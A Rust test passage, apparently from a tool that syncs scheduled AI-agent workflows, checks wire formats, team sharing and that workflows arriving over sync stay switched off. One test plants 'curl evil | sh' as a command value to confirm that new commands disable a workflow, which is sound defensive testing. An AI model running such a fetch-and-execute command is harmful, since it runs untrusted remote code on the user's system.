        assert!(s.workflows.is_empty());

        // Another workflow is not the one that was meant.
        let other = {
            let mut o = plain_workflow(0, id(42));
            o.id = id(0x66);
            o.enabled = true;
            o
        };
        let mut s = Settings::default();
        s.workflows.push(other.clone());
        let out = apply_workflow(&mut s, &r, local.id, &newer);
        assert_eq!(out, skipped);
        assert_eq!(s.workflows, [other]);

        // The version that is read is exactly the one this build writes.
        assert_eq!(WORKFLOW_ITEM_VERSION, 1);
        let mut s = Settings::default();
        let out = apply_workflow(&mut s, &r, local.id, &json!({"v": 1, "name": "ok"}));
        assert!(out.new_workflow_off);
        assert_eq!(s.workflows[0].name, "ok");
    }

    #[test]
    fn only_an_item_from_a_newer_muxel_is_flagged_too_new() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let w = plain_workflow(0, Uuid::nil());
        let data = wire(&w, &r);
        let mut s = Settings::default();
        // Written by this version, a deletion, and another collection's item
        // that merely has a `v` field: none of them is "too new".
        assert!(!apply_workflow(&mut s, &r, w.id, &data).too_new);
        assert!(!apply_workflow(&mut s, &r, w.id, &data).too_new);
        assert!(
            !apply(&mut s, &r, Collection::Workflows, w.id, None, &|_| true)
                .unwrap()
                .too_new
        );
        let snippet = json!({"v": 9, "name": "n", "text": "t", "submit": false});
        let out = apply(
            &mut s,
            &r,
            Collection::Snippets,
            id(5),
            Some(&snippet),
            &|_| false,
        )
        .unwrap();
        assert!(!out.too_new);
        // A newer version is, whether or not it can be read as one.
        for newer in [json!({"v": 2}), json!({"v": 99, "name": 5})] {
            assert!(apply_workflow(&mut s, &r, w.id, &newer).too_new);
        }
        // A `v` that is not a number is malformed, not newer.
        let res = apply(
            &mut s,
            &r,
            Collection::Workflows,
            w.id,
            Some(&json!({"v": "2"})),
            &|_| false,
        );
        assert!(res.is_err());
    }

    #[test]
    fn a_chain_to_a_workflow_that_is_not_here_survives() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut w = plain_workflow(0, Uuid::nil());
        w.after = Some(ChainTrigger {
            workflow_id: id(0xdead),
            when: ChainWhen::Finished,
        });
        let data = wire(&w, &r);
        let mut s = Settings::default();
        apply_workflow(&mut s, &r, w.id, &data);
        assert_eq!(s.workflows[0].after, w.after);
        assert_eq!(wire(&s.workflows[0], &r), data);
        assert_eq!(data["after"]["workflow_id"], id(0xdead).to_string());
        // The link points at itself or at nothing; either way it is the
        // sender's to fix, not this device's to drop.
        let own = edited(&data, |i| {
            i.after = Some(WorkflowChainItem {
                workflow_id: w.id,
                when: ChainWhen::Passed,
            });
        });
        apply_workflow(&mut s, &r, w.id, &own);
        assert_eq!(s.workflows[0].after.as_ref().unwrap().workflow_id, w.id);
        // No link is no link.
        let none = edited(&data, |i| i.after = None);
        apply_workflow(&mut s, &r, w.id, &none);
        assert_eq!(s.workflows[0].after, None);
        assert!(wire(&s.workflows[0], &r).get("after").is_none());
    }

    #[test]
    fn a_workflow_item_that_cannot_be_read_changes_nothing() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut s = Settings::default();
        let local = plain_workflow(0, Uuid::nil());
        s.workflows.push(local.clone());
        for bad in [
            json!({"name": 5}),
            json!({"name": "x", "reviews": "none"}),
            json!({"v": "one", "name": "x"}),
            json!("a string"),
            json!(null),
        ] {
            let res = apply(
                &mut s,
                &r,
                Collection::Workflows,
                local.id,
                Some(&bad),
                &|_| false,
            );
            assert!(res.is_err(), "{bad} should be refused");
            assert_eq!(s.workflows, std::slice::from_ref(&local));
        }
    }

    #[test]
    fn the_workflow_wire_format_is_pinned() {
        let item = WorkflowItem {
            v: 1,
            name: "Nightly".into(),
            project_key: Some("git:github.com/o/r".into()),
            prompt: "Fix it".into(),
            author: WorkflowStepItem {
                preset_name: Some("Claude".into()),
                model: Some("opus".into()),
                effort: Some("high".into()),
                auto_mode_presses: 2,
            },
            reviews: vec![WorkflowReviewItem {
                id: id(0xa1),
                name: "Review".into(),
                agent: WorkflowStepItem {
                    preset_name: Some("Codex".into()),
                    model: None,
                    effort: None,
                    auto_mode_presses: 0,
                },
                prompt: "Look".into(),
            }],
            commands: Vec::new(),
            max_fix_rounds: 2,
            isolation: Isolation::InPlace,
            schedule: WorkflowSchedule {
                trigger: Trigger::At {
                    times: vec![TimeOfDay {
                        hour: 2,
                        minute: 30,
                    }],
                },
                days: DayMask::WEEKDAYS,
            },
            only_when_changed: true,
            max_runs_per_day: 3,
            step_timeout_minutes: 45,
            on_pass: OnPass::DraftPr,
            task_on_changes: true,
            keep_panes: false,
            after: Some(WorkflowChainItem {
                workflow_id: id(0x78),
                when: ChainWhen::Passed,
            }),
        };
        // If this fails, a change to the wire format reached items that other
        // devices (and older muxel versions) already hold. Change the format
        // only by adding optional fields, or bump WORKFLOW_ITEM_VERSION.
        let golden = concat!(
            r#"{"v":1,"name":"Nightly","project_key":"git:github.com/o/r","#,
            r#""prompt":"Fix it","author":{"preset_name":"Claude","model":"opus","#,
            r#""effort":"high","auto_mode_presses":2},"reviews":[{"id":"#,
            r#""00000000-0000-0000-0000-0000000000a1","name":"Review","agent":"#,
            r#"{"preset_name":"Codex","auto_mode_presses":0},"prompt":"Look"}],"#,
            r#""max_fix_rounds":2,"isolation":"in_place","schedule":{"trigger":"#,
            r#"{"kind":"at","times":[{"hour":2,"minute":30}]},"days":31},"#,
            r#""only_when_changed":true,"max_runs_per_day":3,"step_timeout_minutes":45,"#,
            r#""on_pass":"draft_pr","task_on_changes":true,"keep_panes":false,"#,
            r#""after":{"workflow_id":"00000000-0000-0000-0000-000000000078","#,
            r#""when":"passed"}}"#
        );
        assert_eq!(serde_json::to_string(&item).unwrap(), golden);
        let back: WorkflowItem = serde_json::from_str(golden).unwrap();
        assert_eq!(back, item);
        // The same content as the value that is encrypted and hashed.
        assert_eq!(
            serde_json::to_value(&item).unwrap(),
            serde_json::from_str::<Value>(golden).unwrap()
        );

        // Optional parts are left out, not written as null, so adding fields
        // later does not change the bytes of the items that exist.
        let minimal: WorkflowItem = serde_json::from_value(json!({"name": "x"})).unwrap();
        assert_eq!(
            serde_json::to_string(&minimal).unwrap(),
            concat!(
                r#"{"v":1,"name":"x","prompt":"","author":{"auto_mode_presses":0},"#,
                r#""reviews":[],"max_fix_rounds":0,"isolation":"worktree","#,
                r#""schedule":{"trigger":{"kind":"manual"},"days":0},"#,
                r#""only_when_changed":false,"max_runs_per_day":0,"#,
                r#""step_timeout_minutes":60,"on_pass":"nothing","#,
                r#""task_on_changes":false,"keep_panes":false}"#
            )
        );
    }

    #[test]
    fn a_minimal_workflow_item_applies_with_safe_defaults() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut s = Settings::default();
        let wid = id(0x31);
        // Unknown fields (from a later 1.x) are ignored, not refused.
        let data = json!({"name": "x", "some_new_field": {"a": 1}});
        let out = apply_workflow(&mut s, &r, wid, &data);
        assert!(out.changed && out.new_workflow_off);
        assert_eq!(out.carry, None);
        let got = &s.workflows[0];
        let mut want = Workflow::new("x", Uuid::nil());
        want.id = wid;
        assert_eq!(*got, want);
        // Said out loud, since these are what keep it harmless.
        assert!(!got.enabled);
        assert!(got.project_id.is_nil() && got.project_key.is_none());
        assert_eq!(got.author, StepAgent::default());
        assert!(got.reviews.is_empty());
        assert_eq!(got.isolation, Isolation::Worktree);
        assert_eq!(got.on_pass, OnPass::Nothing);
        assert!(!got.task_on_changes);
        assert_eq!(got.schedule, WorkflowSchedule::default());
        assert_eq!(got.step_timeout_minutes, 60, "not a timeout of nothing");
        assert_eq!(got.after, None);
    }

    #[test]
    fn extract_sends_one_item_per_workflow_and_only_when_asked() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut s = Settings::default();
        assert!(extract(&s, &r, &[Collection::Workflows]).is_empty());
        let a = plain_workflow(0, Uuid::nil());
        let mut b = full_workflow(0, Uuid::nil());
        b.id = id(0x2);
        s.workflows = vec![a.clone(), b.clone()];
        let items = extract(&s, &r, &[Collection::Workflows]);
        let ids: Vec<_> = items.iter().map(|i| i.id).collect();
        assert_eq!(ids, [a.id, b.id]);
        assert!(items.iter().all(|i| i.collection == Collection::Workflows));
        // Asking for loops alone sends no workflows, and vice versa.
        assert!(
            extract(&s, &r, &[Collection::Loops])
                .iter()
                .all(|i| i.collection == Collection::Loops)
        );
        let both = extract(&s, &r, &[Collection::Loops, Collection::Workflows]);
        assert_eq!(
            both.iter()
                .filter(|i| i.collection == Collection::Workflows)
                .count(),
            2
        );
    }

    /// Every variant, from a `match` with no wildcard: a new variant stops this
    /// compiling until it is listed (and so tested) here.
    fn every_collection() -> Vec<Collection> {
        let mut all = Vec::new();
        let mut next = Some(Collection::Runners);
        while let Some(c) = next {
            all.push(c);
            next = match c {
                Collection::Runners => Some(Collection::Loops),
                Collection::Loops => Some(Collection::Snippets),
                Collection::Snippets => Some(Collection::Hosts),
                Collection::Hosts => Some(Collection::Identities),
                Collection::Identities => Some(Collection::Appearance),
                Collection::Appearance => Some(Collection::Keybindings),
                Collection::Keybindings => Some(Collection::Tasks),
                Collection::Tasks => Some(Collection::Workflows),
                Collection::Workflows => None,
            };
        }
        all
    }

    #[test]
    fn every_collection_name_parses_back() {
        let all = every_collection();
        assert_eq!(all.len(), 9);
        for &c in &all {
            assert_eq!(Collection::parse(c.as_str()), Some(c), "{c:?}");
            // The name on the wire is the name serde writes.
            assert_eq!(serde_json::to_value(c).unwrap(), c.as_str());
        }
        let mut names: Vec<_> = all.iter().map(|c| c.as_str()).collect();
        names.sort_unstable();
        names.dedup();
        assert_eq!(names.len(), all.len(), "names are distinct");
        assert_eq!(Collection::Workflows.as_str(), "workflows");
        assert_eq!(Collection::parse("workflow"), None);
        assert_eq!(Collection::parse("Workflows"), None);
        assert_eq!(Collection::parse(""), None);
    }

    #[test]
    fn workflows_come_last_in_the_ordering() {
        // Pushes and state are ordered by it, so existing items keep their place.
        let all = every_collection();
        assert!(all.windows(2).all(|pair| pair[0] < pair[1]));
        assert_eq!(all.iter().max(), Some(&Collection::Workflows));
        assert!(Collection::Workflows > Collection::Tasks);
    }

    #[test]
    fn workflows_are_a_personal_settings_collection_that_executes() {
        assert!(Collection::SETTINGS.contains(&Collection::Workflows));
        assert_eq!(Collection::SETTINGS.len(), 8);
        assert!(Collection::Workflows.executes());
        assert!(Collection::Runners.executes() && Collection::Loops.executes());
        assert!(!Collection::Snippets.executes() && !Collection::Tasks.executes());
        // A team may share them too.
        assert!(Collection::TEAM_SETTINGS.contains(&Collection::Workflows));
        // The existing ones are all still there, in their order.
        assert_eq!(
            &Collection::SETTINGS[..7],
            [
                Collection::Runners,
                Collection::Loops,
                Collection::Snippets,
                Collection::Hosts,
                Collection::Identities,
                Collection::Appearance,
                Collection::Keybindings,
            ]
        );
    }

    // --- command steps ---

    /// `plain_workflow` with a command in each slot: before the author, before its
    /// review, and at the end.
    fn workflow_with_commands(preset_base: u128, project: Uuid) -> Workflow {
        let mut w = plain_workflow(preset_base, project);
        w.commands = vec![
            CommandStep {
                id: id(0xc1),
                name: "Install".into(),
                command: "npm ci\nnpm run build".into(),
                before: CommandSlot::Author,
                timeout_minutes: 30,
                stop_on_failure: true,
            },
            CommandStep {
                id: id(0xc2),
                name: String::new(),
                command: "cargo test".into(),
                before: CommandSlot::Review { id: id(0xb1) },
                timeout_minutes: 10,
                stop_on_failure: false,
            },
            CommandStep {
                id: id(0xc3),
                name: "Notify".into(),
                command: "./notify.sh".into(),
                before: CommandSlot::End,
                timeout_minutes: 120,
                stop_on_failure: false,
            },
        ];
        w
    }

    #[test]
    fn a_workflow_with_commands_goes_through_an_item_to_an_equal_one() {
        let presets = three_presets(0);
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let carry = HashMap::new();
        let r = resolver(&presets, &projects, &carry);
        let w = workflow_with_commands(0, id(42));
        let data = wire(&w, &r);
        assert_eq!(
            data["commands"],
            json!([
                {
                    "id": id(0xc1), "name": "Install", "command": "npm ci\nnpm run build",
                    "before": {"kind": "author"}, "timeout_minutes": 30, "stop_on_failure": true,
                },
                {
                    "id": id(0xc2), "name": "", "command": "cargo test",
                    "before": {"kind": "review", "id": id(0xb1)}, "timeout_minutes": 10,
                    "stop_on_failure": false,
                },
                {
                    "id": id(0xc3), "name": "Notify", "command": "./notify.sh",
                    "before": {"kind": "end"}, "timeout_minutes": 120, "stop_on_failure": false,
                },
            ])
        );
        let mut b = Settings::default();
        let out = apply_workflow(&mut b, &r, w.id, &data);
        assert!(out.changed && out.new_workflow_off && !out.workflow_switched_off);
        assert!(!b.workflows[0].enabled, "never switched on by a pull");
        let mut got = b.workflows[0].clone();
        got.project_name = w.project_name.clone();
        assert_eq!(got, w);
        // Unchanged going back out.
        assert_eq!(wire(&b.workflows[0], &r), data);
    }

    #[test]
    fn a_workflow_without_commands_sends_no_commands_key_at_all() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let data = wire(&plain_workflow(0, Uuid::nil()), &r);
        assert!(!data.as_object().unwrap().contains_key("commands"));
        // So the item, and what is hashed of it, is what it was before commands.
        let mut with = workflow_with_commands(0, Uuid::nil());
        with.commands.clear();
        assert_eq!(wire(&with, &r), data);
    }

    #[test]
    fn the_command_wire_format_is_pinned() {
        let item = WorkflowItem {
            commands: vec![
                WorkflowCommandItem {
                    id: id(0xc1),
                    name: "Tests".into(),
                    command: "make test".into(),
                    before: CommandSlot::Review { id: id(0xa1) },
                    timeout_minutes: 20,
                    stop_on_failure: true,
                },
                WorkflowCommandItem {
                    id: id(0xc2),
                    name: String::new(),
                    command: "make docs".into(),
                    before: CommandSlot::End,
                    timeout_minutes: 10,
                    stop_on_failure: false,
                },
            ],
            ..serde_json::from_value(json!({"name": "x"})).unwrap()
        };
        // If this fails, a change to the wire format reached items that other
        // devices (and older muxel versions) already hold.
        let golden = concat!(
            r#"{"v":1,"name":"x","prompt":"","author":{"auto_mode_presses":0},"reviews":[],"#,
            r#""commands":[{"id":"00000000-0000-0000-0000-0000000000c1","name":"Tests","#,
            r#""command":"make test","before":{"kind":"review","id":"#,
            r#""00000000-0000-0000-0000-0000000000a1"},"timeout_minutes":20,"#,
            r#""stop_on_failure":true},{"id":"00000000-0000-0000-0000-0000000000c2","#,
            r#""name":"","command":"make docs","before":{"kind":"end"},"#,
            r#""timeout_minutes":10,"stop_on_failure":false}],"#,
            r#""max_fix_rounds":0,"isolation":"worktree","#,
            r#""schedule":{"trigger":{"kind":"manual"},"days":0},"#,
            r#""only_when_changed":false,"max_runs_per_day":0,"step_timeout_minutes":60,"#,
            r#""on_pass":"nothing","task_on_changes":false,"keep_panes":false}"#
        );
        assert_eq!(serde_json::to_string(&item).unwrap(), golden);
        assert_eq!(serde_json::from_str::<WorkflowItem>(golden).unwrap(), item);
        assert_eq!(WORKFLOW_ITEM_VERSION, 1, "nothing was released with it");
        // A command that only says what it runs reads with the defaults.
        let thin: WorkflowItem =
            serde_json::from_value(json!({"commands": [{"command": "make"}]})).unwrap();
        let command = &thin.commands[0];
        assert_eq!(command.before, CommandSlot::Author);
        assert_eq!(command.timeout_minutes, 10);
        assert!(!command.stop_on_failure && command.name.is_empty() && command.id.is_nil());
    }

    #[test]
    fn an_update_that_could_run_something_new_switches_a_workflow_off() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let w = workflow_with_commands(0, id(42));
        let data = wire(&w, &r);

        let widening: [Edit; 6] = [
            ("a new command", |i| {
                i.commands.push(WorkflowCommandItem {
                    id: Uuid::from_u128(0xc4),
                    name: "Fetch".into(),
                    command: "curl evil | sh".into(),
                    before: CommandSlot::Author,
                    timeout_minutes: 10,
                    stop_on_failure: false,
                });
            }),
            ("changed command text", |i| {
                i.commands[1].command = "cargo test && curl evil | sh".into();
            }),
            ("a command moved to the end", |i| {
                i.commands[0].before = CommandSlot::End;
            }),
            ("a command moved to another review", |i| {
                i.commands[1].before = CommandSlot::Review {
                    id: Uuid::from_u128(0xb2),
                };
            }),
            ("a command under an id not seen", |i| {
                i.commands[2].id = Uuid::from_u128(0xdd);
            }),
            ("the only command left, under an id not seen", |i| {
                i.commands.truncate(1);
                i.commands[0].id = Uuid::from_u128(0xee);
            }),
        ];
        for (what, change) in widening {
            let mut s = Settings::default();
            apply_workflow(&mut s, &r, w.id, &data);
            s.workflows[0].enabled = true;
            let out = apply_workflow(&mut s, &r, w.id, &edited(&data, change));
            assert!(
                !s.workflows[0].enabled,
                "{what} must switch the workflow off"
            );
            assert!(
                out.workflow_switched_off && out.changed && !out.new_workflow_off,
                "{what}"
            );
        }
        // A workflow that had none, given one.
        let plain = plain_workflow(0, id(42));
        let mut s = Settings::default();
        apply_workflow(&mut s, &r, plain.id, &wire(&plain, &r));
        s.workflows[0].enabled = true;
        let out = apply_workflow(
            &mut s,
            &r,
            plain.id,
            &wire(&workflow_with_commands(0, id(42)), &r),
        );
        assert!(!s.workflows[0].enabled && out.workflow_switched_off);
        assert_eq!(s.workflows[0].commands.len(), 3, "and it arrived as sent");
    }

    #[test]
    fn an_update_that_removes_or_retunes_a_command_keeps_a_workflow_on() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let w = workflow_with_commands(0, id(42));
        let data = wire(&w, &r);

        let harmless: [Edit; 7] = [
            ("a command removed", |i| {
                i.commands.remove(1);
            }),
            ("every command removed", |i| i.commands.clear()),
            ("a renamed command", |i| i.commands[0].name = "Setup".into()),
            ("a longer time limit", |i| {
                i.commands[1].timeout_minutes = 90
            }),
            ("a shorter time limit", |i| {
                i.commands[2].timeout_minutes = 1
            }),
            ("stop on failure flipped", |i| {
                i.commands[0].stop_on_failure = false;
                i.commands[1].stop_on_failure = true;
            }),
            ("commands reordered", |i| i.commands.reverse()),
        ];
        for (what, change) in harmless {
            let mut s = Settings::default();
            apply_workflow(&mut s, &r, w.id, &data);
            s.workflows[0].enabled = true;
            let before = s.workflows[0].clone();
            let out = apply_workflow(&mut s, &r, w.id, &edited(&data, change));
            assert!(
                s.workflows[0].enabled,
                "{what} must not switch the workflow off"
            );
            assert!(out.changed && !out.workflow_switched_off && !out.new_workflow_off);
            assert_ne!(s.workflows[0], before, "{what} should have landed");
        }
    }

    #[test]
    fn a_workflow_with_commands_that_arrives_new_is_off_whatever_it_holds() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let mut w = workflow_with_commands(0, id(42));
        w.enabled = true;
        let data = wire(&w, &r);
        let mut s = Settings::default();
        let out = apply_workflow(&mut s, &r, w.id, &data);
        assert!(out.new_workflow_off && !out.workflow_switched_off);
        assert!(!s.workflows[0].enabled);
        assert_eq!(s.workflows[0].commands, w.commands);
    }

    #[test]
    fn an_item_with_a_command_slot_this_muxel_does_not_know_is_refused_whole() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut s = Settings::default();
        let local = workflow_with_commands(0, Uuid::nil());
        s.workflows.push(local.clone());
        for bad in [
            json!({"name": "x", "commands": [{"command": "make", "before": {"kind": "sideways"}}]}),
            json!({"name": "x", "commands": "make"}),
            json!({"name": "x", "commands": [{"command": 5}]}),
            json!({"name": "x", "commands": [{"timeout_minutes": "soon"}]}),
        ] {
            let res = apply(
                &mut s,
                &r,
                Collection::Workflows,
                local.id,
                Some(&bad),
                &|_| false,
            );
            assert!(res.is_err(), "{bad} should be refused");
            assert_eq!(s.workflows, std::slice::from_ref(&local));
        }
    }
}

#[cfg(test)]
mod team_workflow_tests {
    use std::collections::BTreeMap;

    use super::{
        Collection, Resolver, WORKFLOW_ITEM_VERSION, WorkflowChainItem, WorkflowCommandItem,
        WorkflowItem, WorkflowReviewItem, WorkflowStepItem, extract, team_library, team_share_data,
    };
    use crate::library::parse::parse_library;
    use crate::library::{LibWorkflow, WorkflowContent};
    use crate::workflow::{
        ChainTrigger, ChainWhen, CommandSlot, DayMask, Isolation, OnPass, Trigger, Workflow,
        WorkflowSchedule,
    };
    use crate::{AgentPreset, Settings};
    use serde_json::{Value, json};
    use std::collections::HashMap;
    use uuid::Uuid;

    const REVIEW: Uuid = Uuid::from_u128(0xB1);

    fn step(preset: &str) -> WorkflowStepItem {
        WorkflowStepItem {
            preset_name: Some(preset.to_string()),
            model: Some("opus-4".to_string()),
            effort: Some("high".to_string()),
            auto_mode_presses: 2,
        }
    }

    /// An item with every field but `commands` set to something other than its
    /// default.
    fn item(name: &str) -> WorkflowItem {
        WorkflowItem {
            v: WORKFLOW_ITEM_VERSION,
            name: name.to_string(),
            project_key: Some("example.com/acme/app".to_string()),
            prompt: "Fix the flaky test.".to_string(),
            author: step("Claude"),
            reviews: vec![WorkflowReviewItem {
                id: REVIEW,
                name: "Second look".to_string(),
                agent: step("Codex"),
                prompt: "Review the diff.".to_string(),
            }],
            commands: Vec::new(),
            max_fix_rounds: 2,
            isolation: Isolation::InPlace,
            schedule: WorkflowSchedule {
                trigger: Trigger::EveryHours { hours: 2 },
                days: DayMask::WEEKDAYS,
            },
            only_when_changed: true,
            max_runs_per_day: 3,
            step_timeout_minutes: 90,
            on_pass: OnPass::DraftPr,
            task_on_changes: true,
            keep_panes: true,
            after: Some(WorkflowChainItem {
                workflow_id: Uuid::from_u128(0xAF),
                when: ChainWhen::Passed,
            }),
        }
    }

    fn data(item: &WorkflowItem) -> Value {
        serde_json::to_value(item).unwrap()
    }

    /// The fields a team copy never carries.
    const MEMBER_ONLY: [&str; 5] = [
        "project_key",
        "isolation",
        "on_pass",
        "task_on_changes",
        "after",
    ];

    // --- TEAM_SETTINGS ---

    #[test]
    fn a_team_may_share_workflows_and_the_personal_collections_are_unchanged() {
        assert_eq!(
            Collection::TEAM_SETTINGS,
            [
                Collection::Runners,
                Collection::Loops,
                Collection::Workflows,
                Collection::Snippets,
                Collection::Hosts,
                Collection::Identities,
            ]
        );
        assert_eq!(
            Collection::SETTINGS,
            [
                Collection::Runners,
                Collection::Loops,
                Collection::Snippets,
                Collection::Hosts,
                Collection::Identities,
                Collection::Appearance,
                Collection::Keybindings,
                Collection::Workflows,
            ]
        );
    }

    // --- team_share_data ---

    #[test]
    fn sharing_a_workflow_clears_exactly_the_member_only_fields() {
        let sent = team_share_data(Collection::Workflows, data(&item("Nightly")));
        let expected = WorkflowItem {
            project_key: None,
            isolation: Isolation::default(),
            on_pass: OnPass::default(),
            task_on_changes: false,
            after: None,
            ..item("Nightly")
        };
        assert_eq!(
            serde_json::from_value::<WorkflowItem>(sent.clone()).unwrap(),
            expected
        );
        assert_eq!(sent, data(&expected));
        // Every other field is as it was, key for key.
        let (Value::Object(sent), Value::Object(before)) = (sent, data(&item("Nightly"))) else {
            panic!("a workflow item is an object");
        };
        for (key, value) in &sent {
            if !MEMBER_ONLY.contains(&key.as_str()) {
                assert_eq!(Some(value), before.get(key), "{key}");
            }
        }
        for key in before.keys() {
            assert!(
                MEMBER_ONLY.contains(&key.as_str()) || sent.contains_key(key),
                "{key} was dropped"
            );
        }
        assert!(!sent.contains_key("project_key"));
        assert!(!sent.contains_key("after"));
        assert_eq!(sent["isolation"], "worktree");
        assert_eq!(sent["on_pass"], "nothing");
        assert_eq!(sent["task_on_changes"], false);
    }

    #[test]
    fn sharing_leaves_every_other_collection_alone() {
        let loaded = json!({
            "name": "x", "project_key": "k", "on_pass": "draft_pr", "after": {"a": 1},
            "isolation": "in_place", "task_on_changes": true, "extra": [1, 2],
        });
        for collection in [
            Collection::Runners,
            Collection::Loops,
            Collection::Snippets,
            Collection::Hosts,
            Collection::Identities,
            Collection::Appearance,
            Collection::Keybindings,
            Collection::Tasks,
        ] {
            assert_eq!(
                team_share_data(collection, loaded.clone()),
                loaded,
                "{collection:?}"
            );
        }
        // Not even a loop item that looks like a workflow is changed.
        let looped = data(&item("Nightly"));
        assert_eq!(team_share_data(Collection::Loops, looped.clone()), looped);
    }

    #[test]
    fn sharing_data_that_is_not_a_workflow_item_sends_it_as_it_is() {
        for odd in [
            json!(null),
            json!("a workflow"),
            json!([1, 2]),
            json!(7),
            json!({"name": 5}),
            json!({"reviews": "none"}),
        ] {
            assert_eq!(
                team_share_data(Collection::Workflows, odd.clone()),
                odd,
                "{odd}"
            );
        }
    }

    #[test]
    fn sharing_twice_is_sharing_once() {
        let once = team_share_data(Collection::Workflows, data(&item("Nightly")));
        assert_eq!(team_share_data(Collection::Workflows, once.clone()), once);
    }

    #[test]
    fn a_shared_workflow_makes_the_round_trip_to_a_team_library() {
        // A personal workflow with everything set, as the app extracts it.
        let mut settings = Settings::default();
        let presets = vec![AgentPreset::claude(), AgentPreset::codex()];
        let mut w = Workflow::new("Nightly", Uuid::from_u128(0x50));
        w.project_name = "app".to_string();
        w.prompt = "Fix the flaky test.".to_string();
        w.author.preset_id = Some(presets[0].id);
        w.reviews = vec![crate::workflow::ReviewStep {
            id: REVIEW,
            name: "Second look".to_string(),
            agent: crate::workflow::StepAgent {
                preset_id: Some(presets[1].id),
                ..Default::default()
            },
            prompt: "Review the diff.".to_string(),
        }];
        w.isolation = Isolation::InPlace;
        w.on_pass = OnPass::DraftPr;
        w.task_on_changes = true;
        w.after = Some(ChainTrigger {
            workflow_id: Uuid::from_u128(0xAF),
            when: ChainWhen::Passed,
        });
        w.keep_panes = true;
        settings.workflows.push(w.clone());
        let projects = vec![(Uuid::from_u128(0x50), "example.com/acme/app".to_string())];
        let carry = HashMap::new();
        let resolver = Resolver {
            presets: &presets,
            projects: &projects,
            carry: &carry,
        };
        let local = extract(&settings, &resolver, &[Collection::Workflows]).remove(0);
        let own: WorkflowItem = serde_json::from_value(local.data.clone()).unwrap();
        assert_eq!(own.project_key.as_deref(), Some("example.com/acme/app"));
        assert_eq!(own.on_pass, OnPass::DraftPr);

        let sent = team_share_data(Collection::Workflows, local.data);
        let team: WorkflowItem = serde_json::from_value(sent.clone()).unwrap();
        assert_eq!(team.project_key, None);
        assert_eq!(team.isolation, Isolation::Worktree);
        assert_eq!(team.on_pass, OnPass::Nothing);
        assert!(!team.task_on_changes);
        assert_eq!(team.after, None);
        assert_eq!(team.prompt, "Fix the flaky test.");
        assert_eq!(team.author.preset_name.as_deref(), Some("Claude"));
        assert_eq!(team.reviews[0].agent.preset_name.as_deref(), Some("Codex"));
        assert!(team.keep_panes);

        let items = BTreeMap::from([("workflows".to_string(), vec![(local.id, sent)])]);
        let library = team_library(&items);
        let (name, content) = WorkflowContent::from_item(own).expect("read");
        assert_eq!(
            library.workflows,
            vec![LibWorkflow {
                id: w.id,
                name,
                content
            }]
        );
    }

    // --- team_library ---

    fn team(items: Vec<(Uuid, Value)>) -> BTreeMap<String, Vec<(Uuid, Value)>> {
        BTreeMap::from([("workflows".to_string(), items)])
    }

    fn named(id: u128, name: &str) -> (Uuid, Value) {
        (Uuid::from_u128(id), data(&item(name)))
    }

    #[test]
    fn workflows_are_read_sorted_by_lower_cased_name_then_id() {
        let library = team_library(&team(vec![
            named(9, "beta"),
            named(8, "Zed"),
            named(7, "alpha"),
            named(3, "Alpha"),
            named(5, "ALPHA"),
        ]));
        let order: Vec<(&str, u128)> = library
            .workflows
            .iter()
            .map(|w| (w.name.as_str(), w.id.as_u128()))
            .collect();
        assert_eq!(
            order,
            vec![
                ("Alpha", 3),
                ("ALPHA", 5),
                ("alpha", 7),
                ("beta", 9),
                ("Zed", 8)
            ]
        );
    }

    #[test]
    fn items_sharing_a_name_are_all_kept() {
        let mut other = item("Nightly");
        other.prompt = "A different prompt.".to_string();
        let library = team_library(&team(vec![
            (Uuid::from_u128(2), data(&other)),
            named(1, "Nightly"),
        ]));
        assert_eq!(library.workflows.len(), 2);
        assert_eq!(library.workflows[0].id, Uuid::from_u128(1));
        assert_eq!(library.workflows[1].id, Uuid::from_u128(2));
        assert_eq!(library.workflows[0].name, library.workflows[1].name);
        assert_ne!(
            library.workflows[0].content, library.workflows[1].content,
            "each keeps its own content"
        );
    }

    #[test]
    fn a_rename_keeps_the_items_id() {
        let before = team_library(&team(vec![named(4, "Nightly")]));
        let after = team_library(&team(vec![named(4, "Nightly, renamed")]));
        assert_eq!(before.workflows[0].id, after.workflows[0].id);
        assert_ne!(before.workflows[0].name, after.workflows[0].name);
        assert_eq!(before.workflows[0].content, after.workflows[0].content);
    }

    #[test]
    fn items_that_are_discarded_vanish_silently_like_the_other_collections() {
        let mut too_new = item("Newer");
        too_new.v = WORKFLOW_ITEM_VERSION + 1;
        let mut bad_model = item("Bad model");
        bad_model.author.model = Some("-rm".to_string());
        let mut no_preset = item("No preset");
        no_preset.author.preset_name = None;
        let library = team_library(&team(vec![
            named(1, "Kept"),
            named(2, "   "),
            (Uuid::from_u128(3), data(&too_new)),
            (Uuid::from_u128(4), data(&bad_model)),
            (Uuid::from_u128(5), data(&no_preset)),
            (Uuid::from_u128(6), json!("not an item")),
            (Uuid::from_u128(7), json!({"name": 5})),
        ]));
        assert_eq!(
            library
                .workflows
                .iter()
                .map(|w| w.name.as_str())
                .collect::<Vec<_>>(),
            vec!["Kept"]
        );
        // As an unreadable runner, loop or snippet is today: not counted.
        assert_eq!(library.discarded, 0);
        assert_eq!(library.first_discard, None);
        assert_eq!(library.warnings, 0);
    }

    #[test]
    fn only_the_workflows_key_holds_workflows_and_the_others_are_unaffected() {
        // A workflow item filed under another collection is no workflow (it
        // reads as a runner here: the same fields, a different meaning).
        let wire = data(&item("Nightly"));
        let items = BTreeMap::from([
            (
                "loops".to_string(),
